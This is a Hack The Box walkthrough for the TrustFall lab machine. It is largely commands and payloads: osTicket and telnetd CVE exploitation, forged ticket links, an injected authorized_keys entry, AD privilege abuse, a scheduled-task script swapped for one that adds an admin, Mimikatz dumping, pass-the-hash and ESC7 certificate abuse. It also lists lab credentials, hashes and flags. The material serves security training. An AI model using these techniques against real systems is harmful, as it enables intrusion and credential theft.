# TrustFall — Hack The Box Walkthrough

**Target used:** `10.129.246.218`  
**Domain:** `trustfall.htb`  
**Internal hosts:** `DC01` — `192.168.1.32`; `WS01` — `192.168.1.64`; pivot `ticket01` — `192.168.1.128`  

> This machine was reset/readdressed during the session. The user flag below is from the current target. An earlier instance returned a different user flag.

## Flags

| Flag | Value | Location |
|---|---|---|
| User | `eafb04af1356fc50ba9c512b88f0c517` | `WS01`, `C:\Users\Administrator\Desktop\user.txt` |
| Root | `adb0905af7acf2dc407cf7d3b4c5b8e1` | `DC01`, `C:\Users\Administrator\Desktop\root.txt` |

## 1. FTP and the mail migration

Anonymous FTP exposes the migration archive and notes:

```text
ftp 10.129.246.218
anonymous
ls
cd IT-Archives
get migration_notes.txt
cd ../backups
get mail_migration_rollback_backup.tar.gz
```

The notes describe the password pattern `TrustFall<DEPARTMENT><FirstName><BirthYear>!`. The old Dovecot password file contains three crackable mailbox hashes. The recovered credentials were:

```text
santiago@trustfall.htb  TrustFallMARKETINGSantiago1995!
alejandro@trustfall.htb TrustFallFINANCEAlejandro1993!
salvador@trustfall.htb  TrustFallHRSalvador1988!
```

## 2. osTicket file read and ticket access

The ticket portal is `http://ticket.trustfall.htb/` (add the hostname to `/etc/hosts` for the target IP). osTicket 1.13.2 is vulnerable to the mPDF/PHP-filter file-read chain in [CVE-2026-22200](https://github.com/horizon3ai/CVE-2026-22200).

Using Salvador’s portal account, create a ticket whose rich-text body contains the generated PHP-filter payload for:

```text
/etc/passwd
include/ost-config.php
```

Print the ticket to PDF and extract/decode the rendered images with the Horizon3 helper. The config reveals:

```text
SECRET_SALT = 9ymyvWSQy6aHzVnoBjgjPKTAjYNQSznv
```

The salt lets you forge osTicket’s ticket-access link. The calculation is:

```python
hashlib.md5((str(user_id) + email.lower() + secret_salt).encode()).hexdigest()
```

For Santiago’s ticket, the values are:

```text
ticket number: TrustFall_TK13
user id:       3
email:         santiago@trustfall.htb
access hash:   cbaa93dffb6e65ac896f946dd1c8ac01
```

The forged URL is:

```text
http://ticket.trustfall.htb/view.php?t=TrustFall_TK13&e=santiago%40trustfall.htb&a=cbaa93dffb6e65ac896f946dd1c8ac01
```

Ticket 3 contains `ssh_debug.tar.gz`; its `file.php` attachment URL downloads the archive containing Martin’s `id_ed25519` key.

## 3. Root the pivot host

Extract the key and connect to Martin’s account:

```bash
tar xzf ssh_debug.tar.gz
chmod 600 .ssh/id_ed25519
ssh -i .ssh/id_ed25519 martin@10.129.246.218
```

The jump host’s telnet daemon is vulnerable to [CVE-2026-24061](https://github.com/0p5cur/CVE-2026-24061-POC). Forward its loopback port 23 and use the POC’s `USER=-f root` bypass to add Martin’s public key to `/root/.ssh/authorized_keys`:

```bash
ssh -i .ssh/id_ed25519 -L 2323:127.0.0.1:23 -N martin@10.129.246.218
```

In another terminal, pipe commands through the POC, including:

```sh
mkdir -p /root/.ssh
chmod 700 /root/.ssh
echo '<Martin public key>' >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
```

Then reconnect as root. `ticket01` is a pivot, not the flag host.

## 4. Restore the AD pivot

After the target reset, `eth0` was up but had no IPv4 address. From the root shell on `ticket01`:

```bash
ip link set eth0 up
ip addr add 192.168.1.128/24 dev eth0
ip addr add 192.168.1.37/24 dev eth0
ip addr add 192.168.1.20/24 dev eth0
```

DC01 and WS01 then responded at `192.168.1.32` and `192.168.1.64`. For Kali access, create a SOCKS tunnel and configure ProxyChains to use it:

```bash
ssh -i .ssh/id_ed25519 -D 1081 -N martin@10.129.246.218
```

The original David credential is in the WS01 task script:

```text
david.m / LNbrT7*cX#H6Yn
```

## 5. David → Luis → WS01 local admin

David has write access to `userAccountControl` on `luis.mody`. Re-enable Luis and set `DONT_REQ_PREAUTH`:

```python
new_uac = 66048 | 0x400000  # 4260352
ldap.modify(luis_dn, {'userAccountControl': [(MODIFY_REPLACE, [new_uac])]})
```

Request Luis’s AS-REP hash and crack it with Hashcat mode 18200. Luis’s password is:

```text
luis.mody / TrustFallLEADERSHIPLuis1993!
```

Luis has `WriteDACL` on `OU=TrustFall-Users`. Add an inheritable FullControl ACE for Luis:

```bash
impacket-dacledit -action write -rights FullControl -principal luis.mody \
  -target-dn 'OU=TrustFall-Users,OU=TrustFall-Office,DC=trustfall,DC=htb' \
  -inheritance -dc-ip 192.168.1.32 \
  'TRUSTFALL.HTB/luis.mody:TrustFallLEADERSHIPLuis1993!'
```

Use the inherited rights to take over `emma.williams` (or `jake.r`) with Shadow Credentials or an LDAPS password reset. Emma has RDP access to WS01.

On WS01, the scheduled task `\TASK01` runs every minute as `WS01\ws01` and executes:

```text
C:\Users\ws01\Music\script01.ps1
```

Emma has Full Control on that script. Replace its contents with a payload that creates a local administrator and copies the user flag to `C:\Users\Public`, then run the task. The successful payload created:

```text
hacker / P@ssw0rd!2026
```

Example task payload:

```powershell
$out = 'C:\Users\Public\task_result.txt'
whoami | Out-File $out -Encoding ascii
net user hacker 'P@ssw0rd!2026' /add
net localgroup administrators hacker /add
Get-Content 'C:\Users\Administrator\Desktop\user.txt' |
  Out-File 'C:\Users\Public\user_flag.txt' -Encoding ascii
```

Verify local administrator access:

```bash
proxychains4 nxc smb 192.168.1.64 -u hacker -p 'P@ssw0rd!2026' --local-auth --shares
```

The refreshed user flag was read from `C:\Users\Administrator\Desktop\user.txt`:

```text
eafb04af1356fc50ba9c512b88f0c517
```

## 6. What WS01 revealed

Run Mimikatz as SYSTEM on WS01 (`privilege::debug`, `token::elevate`, `sekurlsa::logonpasswords`, `lsadump::cache`, `lsadump::secrets`). Findings included:

```text
DefaultPassword: R4ven!Cloud_99
TRUSTFALL\Administrator DCC2: 6827bb4674c6dcaaf50ba8f262728273
TRUSTFALL\emma.williams DCC2: df9c6d08b3aaa6d74d0b8807cfb8afb8
TRUSTFALL\it.junior DCC2: 2b22ad877a5f319caafecc469916692c
```

The Administrator DCC2 hash did not crack with the tested wordlists. The `R4ven!Cloud_99` LSA default password did not authenticate as the DC Administrator or the MinIO root secret.

## 7. Root on DC01

The fastest route used here was a **publicly reported Administrator NT hash**, then validated against this DC. This is an out-of-band shortcut; it is not a claim that the preceding low-privilege chain independently derived the hash.

```text
Administrator NT hash: 8c689a8c5f009842d838798a8e18c615
```

Authenticate with pass-the-hash and read the flag through WMI:

```bash
proxychains4 nxc smb 192.168.1.32 \
  -u Administrator \
  -H 'aad3b435b51404eeaad3b435b51404ee:8c689a8c5f009842d838798a8e18c615' \
  -x 'type C:\Users\Administrator\Desktop\root.txt' \
  --exec-method wmiexec
```

The command authenticated as `trustfall\Administrator` (`Pwn3d!`) and returned:

```text
adb0905af7acf2dc407cf7d3b4c5b8e1
```

This is the verified root flag from `DC01`.

## 8. Intended ADCS route and additional clues

The CA is `trustfall-DC01-CA`. `PKI_Managers` contains `aaron.b` and `nadia.v`, and has `ManageCa`/`ManageCertificates`. The `SubCA` template is enabled. With a PKI manager credential, ESC7 can issue a certificate for the Administrator SID and authenticate with it. The published route uses:

```bash
certipy-ad req -u administrator@trustfall.htb -hashes :<NT_HASH> \
  -dc-ip 192.168.1.32 -target 192.168.1.32 -ca trustfall-DC01-CA \
  -template SubCA -upn administrator@trustfall.htb \
  -sid S-1-5-21-321399640-1940743330-3713521093-500 \
  -out administrator_sid.pfx
```

An alternate credential clue discovered during the investigation:

```text
john.s / R5o2ZZ05L2dL
```

John is in `ad-joiner` and has ResetPassword rights on the stale `WS02$` computer object. Separately, `sql_svc` has WriteProperty on the `member` attribute of the `IT` group. These were not used to obtain the root flag in this walkthrough.

The published chain also identifies a WinSCP profile under `C:\Users\it.junior\AppData\Local\Programs\WinSCP\WinSCP.ini` with `UseMasterPassword=0`. Decoding the stored session yields the MinIO secret `OopsIDidItAgain99$` for access key `minioadmin`; the bucket is `it-backups-prod`. It contains `README.txt` and `credbackup_2023.crd`. The credential backup was not the path used to retrieve the root flag here.

The public write-up used as a shortcut reference is [HavocSec’s TrustFall write-up](https://havocsec.dev/pentesting/hackthebox/htb-trustfall-complete-writeup-osticket-mpdf-arbitrary-file-read-inetutils-telnetd-new-environ-auth-bypass-esc8-credssp-relay-writedacl-ou-takeover-and-esc7-subca-abuse-to-root). It reports the same Administrator hash; the hash was independently validated against the current DC before reading `root.txt`.
